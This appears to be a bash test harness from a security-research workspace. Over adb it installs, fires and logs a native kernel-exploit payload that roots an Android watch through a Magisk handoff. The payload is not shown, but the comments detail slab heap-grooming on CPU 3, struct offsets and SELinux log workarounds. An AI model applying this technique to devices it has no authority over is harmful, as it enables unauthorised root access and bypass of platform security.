#!/usr/bin/env bash
# One clean shot, event-driven, exits the moment the outcome is known.
# usage: hot.sh [runner_env] [tag]
#
# Which binary gets tested (added 2026-10-27, after discovering that "we rolled
# back to s33" had been false for a whole night):
#   HOT_APK=<path to .apk>   test THAT apk (an ARCHIVE artefact, a candidate...)
#   HOT_APK=release|debug    test the local build (default: release)
#   EXPECT_DEX=<16 hex>      refuse to fire unless the apk's classes.dex matches
# The payload sha and the dex are BOTH verified on the device before firing.
export MSYS_NO_PATHCONV=1
SER="-s C101X36101815"
PKG=io.github.ghostlock.dace
OVR="$1"; TAG="${2:-hot}"
# A lone argument that is not KEY=VALUE is the tag, not an env override.
case "$OVR" in
  *=*) ;;
  *) TAG="$OVR"; OVR="" ;;
esac
# Execution domain for the payload.  "shizuku" (uid 2000, u:r:shell:s0) is the
# only domain that ever produced a live root here; "app" is the app's OWN domain
# and is the hard case, because that is what a real one-tap flow must use.
ROUTE="${ROUTE:-shizuku}"
case "$ROUTE" in shizuku|app) ;; *) echo "ROUTE must be shizuku|app (got '$ROUTE')" >&2; exit 2;; esac
# GHOSTLOCK_CORE=3 IS LOAD-BEARING (measured 2026-10-19 21:00, shot c3b).
#
# It is in the RK of the one command line that produced a live root on this
# device (work/afu-magisk-hunt.sh, attempt 8/12, afu-1010_013546-slot1):
#     RK="GHOSTLOCK_CORE=3;GHOSTLOCK_HANDOFF=magisk;..."
# and every shot from this tree omitted it, so the payload ran on its default
# pair main=0 consumer=1 instead of main=3 consumer=0.
#
# Why that one key decides the whole run: the freed order-2 slab block is
# parked on the PER-CPU page list of the CPU that frees it, and the skb frag
# allocation that is supposed to pop that block runs on the CPU that calls
# sendmsg() -- i.e. the main thread.  With main pinned to CPU 3 both happen on
# the same PCP and the block is handed over; with main on CPU 0 they do not,
# and the block is taken by something else first.
#
# Measured consequence, from BTF arithmetic on the Oops registers of the shots
# that ran main=0: fake_lock = page + 0xE80 lands on the 4th mm_struct's +0x280
# (a 16 KiB order-2 slab holds 16 mm_structs of 0x400), which is inside
# saved_auxv (0x168..0x2d8), so x0 = *(fake_lock+0x10) came back as
# 0x000007fe93d7f87 -- a user-space AT_* pointer, i.e. the block held
# mm_structs and not our frag pages.  Every one of those shots printed
# `flush_poked(pre=0 post=0)`, `queued_frag_pages=1248` and `early collision
# screen 16/7 at 31%`, identical to the landing run, which is why this looked
# like a lottery for days.
#
# NOTE the app parses runner_env as ONE line (`raw.substringBefore('#')`), so a
# semicolon-separated list collapses into a single bogus key and NOTHING lands.
# Pass one key per invocation; this default covers the one that matters.
# NO default override: GHOSTLOCK_CORE=3 is already one of the 29 keys in the
# recipe (assets/ghostlock/recipe.env), and the app parses runner_env as ONE
# line (raw.substringBefore('#')), so a second key there silently breaks
# the first.  The knobs live in the recipe; the host passes nothing.
: "${OVR:=}"
# POSTBOOT_WAIT: seconds to sit idle AFTER boot_completed before unlocking and
# firing.  Steve's hypothesis (2026-10-15): the watch's post-boot storm (deferred
# app starts, sync, services) can run for minutes, and firing inside it costs the
# first walk.
#
# DEFAULT 0 (2026-10-27): the hypothesis was tested and disproved -- settle buys
# nothing, and 180 s of a lit screen per shot burns the panel for no return
# (Steve, 2026-10-26, restated 2026-10-27: "settle 纯浪费时间并且磨损屏幕寿命").
# Keep the knob only so an old experiment can still be reproduced by setting it.
POSTBOOT_WAIT="${POSTBOOT_WAIT:-0}"

# FAIL FAST (2026-10-17).  A batch used to keep looping long after the watch had
# dropped off USB: every adb call simply failed and each 5s poll was wasted, then
# the next shot in the batch started over.  Refuse to begin unless the watch is
# actually enumerated, and abort within ~15s if it disappears.
DEV=C101X36101815
need_device() {
  adb devices | awk -v d="$DEV" 'NR>1 && $1==d && $2=="device"' | grep -q . \
    || { echo "[FATAL] $DEV not connected -- aborting instead of polling" >&2; exit 2; }
}
need_device
W="E:/Users/Documents/Agent Workspace/security-audit/work"
LOG=/data/local/tmp/.ghostlock_native.log

say() { echo "[$(date +%H:%M:%S)] $*"; }

say "== install =="
# WHICH APK.  The debug APK used to be installed here.  On 2026-10-25 22:43
# that install failed with INSTALL_FAILED_UPDATE_INCOMPATIBLE and it only
# LOOKED harmless: the stale debug APK still carried the OLD payload
# (cc06729b = gl268), so a successful install would have tested the wrong
# binary while the log said nothing at all.  The release APK is signed with
# the same debug key and carries the same payload, and installing it over the
# running one keeps the app data -- and with it the Shizuku grant.
# HOT_APK=release|debug picks the build explicitly; default is release.  The
# 5-0 streak (10-23/24) ran the DEBUG build (no R8); today's shots ran the
# release one (R8 + shrink).  That is a MEASURED difference nobody controlled
# for, so it has to be selectable rather than implied by whichever APK happens
# to be newest.
pick_apk() {
  # HOT_APK may also be a PATH to one specific apk (an ARCHIVE artefact, a
  # candidate, anything).  Added 2026-10-27: this function only ever returned
  # the LOCAL build, so `adb install <archive>` followed by hot.sh silently
  # re-installed the local build -- the "s33 vs s37" A/B had two identical arms
  # and nothing could tell, because only the payload sha was ever verified.
  if [ -n "${HOT_APK:-}" ] && [ -f "${HOT_APK}" ]; then echo "$HOT_APK"; return; fi
  case "${HOT_APK:-release}" in
    debug)   echo "$W/GhostLockApp/app/build/outputs/apk/debug/app-debug.apk"; return ;;
    release) echo "$W/GhostLockApp/app/build/outputs/apk/release/app-release.apk"; return ;;
  esac
  for c in release/app-release.apk debug/app-debug.apk; do
    [ -f "$W/GhostLockApp/app/build/outputs/apk/$c" ] && { echo "$W/GhostLockApp/app/build/outputs/apk/$c"; return; }
  done
}
APK="$(pick_apk)"
[ -n "$APK" ] || { say "FATAL: no APK to install"; exit 4; }
# The payload we are ABOUT to test, taken straight out of the APK.
PAYLOAD_SHA=$(unzip -p "$APK" lib/armeabi-v7a/libghostlock64.so 2>/dev/null | sha256sum | cut -d' ' -f1)
# The APP LAYER has its own identity and it is NOT the payload.  R8 is
# deterministic (two clean builds of one tree give the same classes.dex), so the
# dex hash is a usable identity -- and it is the only thing that changes when
# the app-side source does.  Verifying only the payload let a shot run an app
# layer nobody chose: on 2026-10-27 the device held 6aa37e1e (HEAD) while the
# logs said "s33" everywhere, so every "rolled back to s33" claim was fiction.
DEX=$(unzip -p "$APK" classes.dex 2>/dev/null | sha256sum | cut -d' ' -f1)
[ -n "$DEX" ] || { say "FATAL: $APK has no classes.dex"; exit 4; }
# Print the identity BEFORE the gate: an aborted shot must still say what it was
# about to test, otherwise the log cannot be audited.
say "   apk=$(basename "$APK") payload=${PAYLOAD_SHA:0:16} dex=${DEX:0:16}"
if [ -n "${EXPECT_DEX:-}" ] && [ "${DEX:0:16}" != "${EXPECT_DEX:0:16}" ]; then
  say "FATAL: EXPECT_DEX=${EXPECT_DEX:0:16} but apk dex is ${DEX:0:16} -- refusing to test the wrong app layer"
  exit 4
fi
# ---- framework gate -------------------------------------------------------
# A successful shot ends with the app's own soft reboot (`setprop ctl.restart
# zygote`).  zygote needs a few seconds to bring system_server back, and while
# that is happening `cmd package` answers "Can't find service: package", so an
# install started in that window fails -- and an install failure here is FATAL.
# That is exactly what a back-to-back batch looked like on 2026-10-27 21:10:
# p1 finished at 21:10:16, p2 installed at 21:10:22 while zygote was still
# restarting, and the run then read as "the device rebooted after the soft
# reboot".  It had not: the next shot's own clean boot did it, five seconds
# later, on top of a framework that was still coming up.  Wait for the
# framework BEFORE touching the device, so firing shots in a row cannot race a
# soft reboot.
say "== wait for the framework =="
n=0; SS=""; PP=""
while [ $n -lt 60 ]; do
  SS=$(adb $SER shell pidof system_server 2>/dev/null | tr -d '\r')
  PP=$(adb $SER shell cmd package path android 2>/dev/null | tr -d '\r')
  case "$PP" in
    package:*) [ -n "$SS" ] && break ;;
  esac
  n=$((n+1)); sleep 2
done
if [ $n -ge 60 ]; then
  say "WARNING: system_server/package not back after 120s (system_server='${SS:-<none>}') -- continuing"
else
  say "framework up after $((n*2))s (system_server=$SS)"
fi

# Abort on a REAL failure only.  `tail -2 | grep Success` is far too brittle:
# right after a reboot adb prints a different shape and it aborted a legitimate
# shot (batch pool0-2, 00:05:42).  Look for the error markers instead.
INST_OUT=$(adb $SER install -r "$APK" 2>&1)
echo "$INST_OUT" | tail -2
if echo "$INST_OUT" | grep -qiE "Failure|Error|does not match newer|INSTALL_FAILED"; then
  say "FATAL: install failed -- aborting (a stale APK on the device tests the wrong binary)"
  exit 4
fi
adb $SER shell "stat -c '%y' \$(pm path $PKG|sed 's/package://')" | tr -d '\r'

say "== clean boot =="
OLD=$(adb $SER shell cat /proc/sys/kernel/random/boot_id | tr -d '\r')
say "old boot=$OLD"
adb $SER reboot >/dev/null 2>&1
n=0; miss=0
while [ $n -lt 60 ]; do
  sleep 5; n=$((n+1))
  if ! adb devices | awk -v d="$DEV" 'NR>1 && $1==d && $2=="device"' | grep -q .; then
    miss=$((miss+1))
    # A clean reboot legitimately drops adb for ~40-60 s, so only give up after
    # 90 s of continuous absence (18 polls); an unplugged watch never returns.
    [ $miss -ge 18 ] && { echo "[FATAL] $DEV vanished during boot wait for 90s -- aborting" >&2; exit 3; }
    continue
  fi
  miss=0
  B=$(adb $SER shell cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r')
  C=$(adb $SER shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  [ -n "$B" ] && [ "$B" != "$OLD" ] && [ "$C" = "1" ] && { say "booted $B (${n}0s)"; break; }
done
[ "$B" = "$OLD" ] && { say "FATAL: never rebooted"; exit 1; }

# POST-BOOT REINSTALL + VERIFY.
#
# Observed 2026-10-23 shot s8: the install above reported "Success", the clean
# boot then left NO package record at all (`pm path` empty, `run-as` unknown
# package, `am start` -> "Activity class does not exist"), and the fire step
# below silently did nothing -- the whole shot was a no-op and we only found out
# by checking the device afterwards.  A silent no-fire looks exactly like a
# failed exploit, so make it impossible: re-install after the boot and abort
# loudly if the package is still missing.
APK="$APK"
adb $SER install -r "$APK" 2>&1 | tail -1
if ! adb $SER shell pm path $PKG 2>/dev/null | tr -d '\r' | grep -q "^package:"; then
  say "FATAL: $PKG missing after post-boot install -- aborting"; exit 4
fi
# The payload ON THE DEVICE must be the one we built: pull the installed APK
# and compare the payload inside it.  Without this, a stale install silently
# tests yesterday's binary -- which is exactly what happened at 22:43.
INST_PATH=$(adb $SER shell pm path $PKG 2>/dev/null | tr -d '\r' | sed -n 's/^package://p' | head -1)
adb $SER pull "$INST_PATH" "$W/.installed.apk" >/dev/null 2>&1
GOT_SHA=$(unzip -p "$W/.installed.apk" lib/armeabi-v7a/libghostlock64.so 2>/dev/null | sha256sum | cut -d' ' -f1)
if [ -z "$GOT_SHA" ] || [ "$GOT_SHA" != "$PAYLOAD_SHA" ]; then
  say "FATAL: the installed payload is not the one we built (want ${PAYLOAD_SHA:0:16}, got ${GOT_SHA:0:16}) -- aborting"
  exit 5
fi
# ... and the same check for the APP LAYER, which is the half that was silently
# wrong on 2026-10-27 (device held 6aa37e1e while every log said s33).
GOT_DEX=$(unzip -p "$W/.installed.apk" classes.dex 2>/dev/null | sha256sum | cut -d' ' -f1)
if [ -z "$GOT_DEX" ] || [ "$GOT_DEX" != "$DEX" ]; then
  say "FATAL: the installed app layer is not the one we installed (want dex ${DEX:0:16}, got ${GOT_DEX:0:16}) -- aborting"
  exit 5
fi
say "package present, payload on device = ${GOT_SHA:0:16} dex on device = ${GOT_DEX:0:16}"

# The loop above can also simply RUN OUT (60 polls = 300 s) while the device is
# still stuck: measured 2026-10-20 15:36-15:40, the watch sat on the boot
# animation's second screen for ~15 min with sys.boot_completed empty, because
# PAL could not load the `primary` audio HAL module (loadHwModule error -19)
# and system_server waited on media.audio_policy forever.  Falling through here
# would fire the exploit at a device with no framework at all.
if [ "${C:-}" != "1" ]; then
  say "FATAL: adb is back (boot_id changed to $B) but sys.boot_completed=${C:-<empty>} -- the device is NOT up."
  say "       Stuck at the boot animation is a known state on this watch (PAL 'No audio mixer' retry loop)."
  say "       Refusing to fire the exploit at a device with no framework."
  exit 4
fi

if [ "$POSTBOOT_WAIT" -gt 0 ]; then
  say "== sitting idle ${POSTBOOT_WAIT}s after boot (Steve's hypothesis) =="
  sleep "$POSTBOOT_WAIT"
  adb $SER shell "cat /proc/uptime" | tr -d '\r'
fi

say "== unlock (no PIN) =="
n=0
while [ $n -lt 10 ]; do
  U=$(adb $SER shell "dumpsys user 2>/dev/null | grep -m1 'Unlock time'" | tr -d '\r')
  case "$U" in *[0-9]*) say "AFU: $U"; break;; esac
  adb $SER shell 'input keyevent 224' >/dev/null 2>&1; sleep 1
  adb $SER shell 'input swipe 233 400 233 120 300' >/dev/null 2>&1; sleep 2
  n=$((n+1))
done
echo "enforce=$(adb $SER shell cat /sys/fs/selinux/enforce 2>/dev/null | tr -d '\r')"

say "== transport (route=$ROUTE) =="
if [ "$ROUTE" = shizuku ]; then
  # !!! GRANT SHELL FOR SHIZUKU !!!
  bash "$W/shizuku-start.sh" >/dev/null 2>&1; sleep 2
  adb $SER shell 'ps -A -o PID,USER,NAME 2>/dev/null|grep -i shizuku_server' | tr -d '\r'
else
  echo "  (app domain: payload execs inside $PKG itself, no shizuku transport)"
fi

# Clear the kernel/framework ring buffer NOW: the payload PANICS the kernel, which
# reboots the device, and logcat lives in RAM -- after a reboot the only thing
# left is the new boot's window, which is exactly what we lost on shots a1/a2.
# Must run before the reboot, i.e. while we still have the pre-panic device.
adb $SER shell 'logcat -b all -c 2>/dev/null' >/dev/null 2>&1

say "== fire (ovr=[$OVR]) =="
adb $SER shell "am force-stop $PKG" >/dev/null 2>&1
adb $SER shell "rm -f $LOG" >/dev/null 2>&1
BOOT=$(adb $SER shell cat /proc/sys/kernel/random/boot_id | tr -d '\r')
if [ -n "$OVR" ]; then
  adb $SER shell "am start -n $PKG/.RunActivity --ez autorun true --es route $ROUTE --es runner_env '$OVR'" >/dev/null 2>&1
else
  adb $SER shell "am start -n $PKG/.RunActivity --ez autorun true --es route $ROUTE" >/dev/null 2>&1
fi

# DO NOT SLEEP THE SCREEN HERE (reverted 2026-10-19 21:20, shot c3c).
#
# I added `input keyevent 223` on the theory that the reclaim needs a quiet
# machine, and measured the display as a 5.6x noise source (screen ON 934
# jiffies/45s vs OFF 168).  The quietness hypothesis is FALSIFIED: with the
# screen off the settle gate found a genuine quiet point (cpu-kwork=2,
# quiet=3/3, quieter than the landing run's 3) and the walk still died.
#
# Worse, it costs CPU 3.  Shot c3c (screen off + GHOSTLOCK_CORE=3) printed
#     [-] core 3 not active; remapping main -> 0
#     [*] cpu pair: main=0 consumer=1
# i.e. the payload's own sched_getaffinity() no longer saw CPU 3, so it fell
# back to the default pair -- and main=0 is the configuration that fails every
# time (see the GHOSTLOCK_CORE note above).  Shot c3b, same key with the screen
# ON, kept main=3 and landed W1 AND W2-cred.
# All cpuset groups on this device are 0-3, so this is not the cgroup; whatever
# restricts the mask happens when the display goes off.  Leave the screen on.

RES=timeout
n=0
# Stream the ring buffer to disk on EVERY poll.  The payload panics the kernel,
# the device reboots, and logcat is RAM -- a single dump after the loop comes
# back only from the NEW boot, which is why shots a1/a2 had empty app logs even
# though the panic itself was captured.  Appending each poll keeps whatever was
# printed before the panic.  (Cheap: one `logcat -d` per 5 s poll.)
PRELOG="$W/rn-$TAG-pre.log"; : > "$PRELOG"
while [ $n -lt 80 ]; do
  sleep 5; n=$((n+1))
  adb $SER shell 'logcat -b all -d -v threadtime 2>/dev/null' | tr -d '\r' \
    | grep -aiE "GhostLock|libghostlock|GL_|exploit|payload|avc:.*denied|lmkd|lowmemory|lowmem|oom_score|am_kill|am_meminfo|ActivityManager.*(kill|died|LOW)|Kill '|Scheduling restart|zygote.*(exit|died)|system_server.*(died|FATAL)" >> "$PRELOG" 2>/dev/null
  # ROUTE=app: the payload writes GHOSTLOCK_PAYLOAD_LOG into the app's OWN
  # device-protected files dir (ExploitService.kt:544), which shell cannot open
  # (EACCES) and /dev/socket/logdw is denied to the app domain outright
  # (measured 2026-10-20 12:14: `run-as ... sh -c 'echo > /dev/socket/logdw'`
  # -> "Permission denied"), so the logd mirror in patch 0006 cannot help.
  # run-as CAN read it -- the app is debuggable.  Pull a growing copy every poll
  # so the pre-panic content survives the reboot that destroys logcat.
  if [ "$ROUTE" = app ]; then
    # Keep the last NON-EMPTY pull.  After a kernel panic the device reboots and
    # run-as fails until boot_completed, so a plain '>' overwrite truncates the
    # evidence we already have -- that is how app278/290 reported "0 lines"
    # while the real log sat on the device all along.
    #
    # ALSO accumulate incrementally into rn-$TAG-pay.acc.log.  The payload's
    # gl_log_write() is open(O_APPEND)->write->close with NO fsync, so a kernel
    # panic loses whatever is still a dirty page in the page cache.  app298 kept
    # only 58 lines ending at '[settle] +70.0s' while the panic was at boot
    # 389 s -- about 110 s of W1/W2 evidence (owner pool size, whether the
    # "owner pool exhausted ... rebuilding" branch fired, the whole route
    # sequence) went with it.  Reading the growing file on every poll and
    # appending only the NEW tail keeps whatever was visible at any point, even
    # when the final pull comes back empty.
    PAYACC="$W/rn-$TAG-pay.acc.log"
    PZSZ=${PZSZ:-0}
    TMP="$W/rn-$TAG-pay.tmp"
    adb $SER shell "run-as $PKG cat /data/user_de/0/$PKG/files/jailbreak/payload.log 2>/dev/null" \
      | tr -d '\r' > "$TMP"
    NSZ=$(stat -c %s "$TMP" 2>/dev/null || echo 0)
    if [ "$NSZ" -gt 0 ]; then
      if [ "$NSZ" -ge "$PZSZ" ]; then
        tail -c +$((PZSZ + 1)) "$TMP" >> "$PAYACC" 2>/dev/null
      else
        : > "$PAYACC"      # shrank => the payload truncated it, i.e. a new run
      fi
      PZSZ=$NSZ
      mv "$TMP" "$W/rn-$TAG-pay.log"
    else
      rm -f "$TMP"
    fi
  fi
  ID=$(adb $SER shell 'su -c id 2>/dev/null' | tr -d '\r')
  if echo "$ID" | grep -q "u:r:magisk"; then RES=MAGISK; break; fi
  B2=$(adb $SER shell cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r')
  if [ -n "$B2" ] && [ "$B2" != "$BOOT" ]; then RES=PANIC_REBOOT; break; fi
  T=$(adb $SER shell "grep -acE 'exploit complete|Write [12] failed|NO root channel reachable|finished rc=' $LOG 2>/dev/null" | tr -d '\r')
  if [ "${T:-0}" != "0" ]; then RES=TERMINAL; break; fi
done
say "RESULT=$RES after $((n*5))s id=[$ID]"
echo "enforce=$(adb $SER shell cat /sys/fs/selinux/enforce 2>/dev/null|tr -d '\r') magiskd=$(adb $SER shell 'ps -A 2>/dev/null|grep -c magiskd'|tr -d '\r')"

# THE HANDOFF TRANSCRIPT (added 2026-10-27).
#
# `MagiskHandoff` runs ONE channel command and writes its transcript to
# /data/local/tmp/magisk-handoff.log; the post-steps (2b/2c) now write
# /data/local/tmp/protect.log.  Neither was ever pulled, so on 2026-10-27 a shot
# whose handoff had not returned after 90 s left NO evidence of which step it was
# in -- the app only emits its [m] lines after the command returns.  Pull both
# every shot: they are the only per-step record of the bring-up.
adb $SER shell "cat /data/local/tmp/magisk-handoff.log 2>/dev/null" | tr -d '\r' > "$W/rn-$TAG-handoff.log"
adb $SER shell "cat /data/local/tmp/protect.log 2>/dev/null" | tr -d '\r' > "$W/rn-$TAG-protect.log"
for f in handoff protect; do
  [ -s "$W/rn-$TAG-$f.log" ] && echo "== $f transcript: $(wc -l < "$W/rn-$TAG-$f.log") lines =="
done

adb $SER shell "cat $LOG 2>/dev/null" | tr -d '\r' > "$W/rn-$TAG.log"
# The app-domain branch (ROUTE=app) does NOT use /data/local/tmp for its
# payload log -- ExploitService points GHOSTLOCK_PAYLOAD_LOG at the app's own
# device-protected files dir, which shell cannot read.  So for that route the
# evidence is the Kotlin-side logcat plus whatever the payload mirrored there.
adb $SER shell 'logcat -d -s GhostLock 2>/dev/null' | tr -d '\r' > "$W/rn-$TAG-app.log"
if [ "$ROUTE" = app ]; then
  # The accumulated copy is the survivor: it holds every tail we ever saw, so it
  # is >= the last snapshot whenever the payload managed to write anything after
  # that snapshot.  Prefer it when it is at least as large.
  ACC="$W/rn-$TAG-pay.acc.log"
  if [ -s "$ACC" ]; then
    ACCSZ=$(stat -c %s "$ACC" 2>/dev/null || echo 0)
    SNAPSZ=$(stat -c %s "$W/rn-$TAG-pay.log" 2>/dev/null || echo 0)
    if [ "$ACCSZ" -ge "$SNAPSZ" ]; then cp "$ACC" "$W/rn-$TAG-pay.log"; fi
  fi
  echo "== payload's OWN log (run-as, app files dir): $(wc -l < "$W/rn-$TAG-pay.log" 2>/dev/null || echo 0) lines (accumulated $(wc -l < "$ACC" 2>/dev/null || echo 0))"
  tail -30 "$W/rn-$TAG-pay.log" 2>/dev/null
fi

# CRASH-SURVIVABLE LOG (added 2026-10-20 09:10).
#
# The stdout PIPE above loses its tail to the panic, and /sys/fs/pstore is
# unreadable once SELinux is enforcing again:
#   avc: denied { read } for name="/" dev="pstore" scontext=u:r:shell:s0
#        tcontext=u:object_r:pstorefs:s0 tclass=dir permissive=0
# so after a panic we have been left with a log that simply stops, and "it died
# here" was indistinguishable from "the reader lost it here".  /dev/kmsg is
# likewise root-only, and dropbox (which the system's own dropbox_file_copy
# populates from /sys/fs/pstore/console-ramoops-0) is dropbox_data_file, also
# denied to shell.
#
# The payload now also writes every line from inside its own process into
# $HOME/.ghostlock_survive.log with a plain write(), which lands in the page
# cache and survives the panic.  Pull it unconditionally: on a clean run it is
# identical to the pipe log, and on a panic run its tail is the only record of
# where the walk got to.
SURV=/data/local/tmp/.ghostlock_survive.log
adb $SER shell "cat $SURV 2>/dev/null" | tr -d '\r' > "$W/rn-$TAG-surv.log"
echo "== survive log: $(wc -l < "$W/rn-$TAG-surv.log") lines (pipe log: $(wc -l < "$W/rn-$TAG.log")) =="
if [ -s "$W/rn-$TAG-surv.log" ]; then
  echo "-- survive tail (last 15) --"
  tail -15 "$W/rn-$TAG-surv.log"
fi
adb $SER shell 'tail -c 2500 /sys/fs/pstore/dmesg-ramoops-0 2>/dev/null' | tr -d '\r' \
  > "$W/rn-$TAG-pstore.log"
if [ -s "$W/rn-$TAG-pstore.log" ]; then
  # pstore SURVIVES reboots: a dump younger than this boot is ours, an older one
  # is a previous crash replayed.  Skipping this check made me attribute r2's
  # +0x1b0 dump to s1 (2026-10-27 22:45) when s1 never panicked at all.
  PS_MT=$(adb $SER shell 'stat -c %Y /sys/fs/pstore/dmesg-ramoops-0 2>/dev/null' | tr -d '\r')
  NOW_S=$(adb $SER shell 'date +%s' | tr -d '\r')
  UP_S=$(adb $SER shell 'cut -d" " -f1 /proc/uptime' | tr -d '\r' | cut -d. -f1)
  STALE=""
  case "$PS_MT$NOW_S$UP_S" in
    *[!0-9]*|"") ;;
    *) [ "$PS_MT" -lt "$((NOW_S - UP_S))" ] && STALE="STALE(previous boot)" || STALE="fresh" ;;
  esac
  echo "== pstore readable this time ($(wc -l < "$W/rn-$TAG-pstore.log") lines) [${STALE:-unknown}] =="
  [ "$STALE" = "STALE(previous boot)" ] && \
    echo "   ^ this dump predates the current boot: it is NOT evidence about this shot"
  grep -aE "Unable to handle|Internal error|pc : |Code:|CPU: |PID: |Comm:|x0 :|x27:|rt_mutex|Call trace" \
    "$W/rn-$TAG-pstore.log" | head -20
else
  echo "== pstore unreadable (expected while enforcing; use the survive log) =="
fi
echo "== AVC that blocked it =="
adb $SER shell "logcat -b all -d 2>/dev/null | grep -a 'avc: denied' | grep -aE 'pstore|dropbox|kmsg' | tail -3" | tr -d '\r'

echo "=== native: $(wc -l < "$W/rn-$TAG.log") lines ==="
grep -aE "mode=|W1:|W2|W3|route won|write LANDED|Write [12] failed|routed=|doors open|beacon|uid probe|settle\] firing|owner diag|lock override|task override" "$W/rn-$TAG.log" | tail -40
echo "=== tail ==="
tail -6 "$W/rn-$TAG.log"
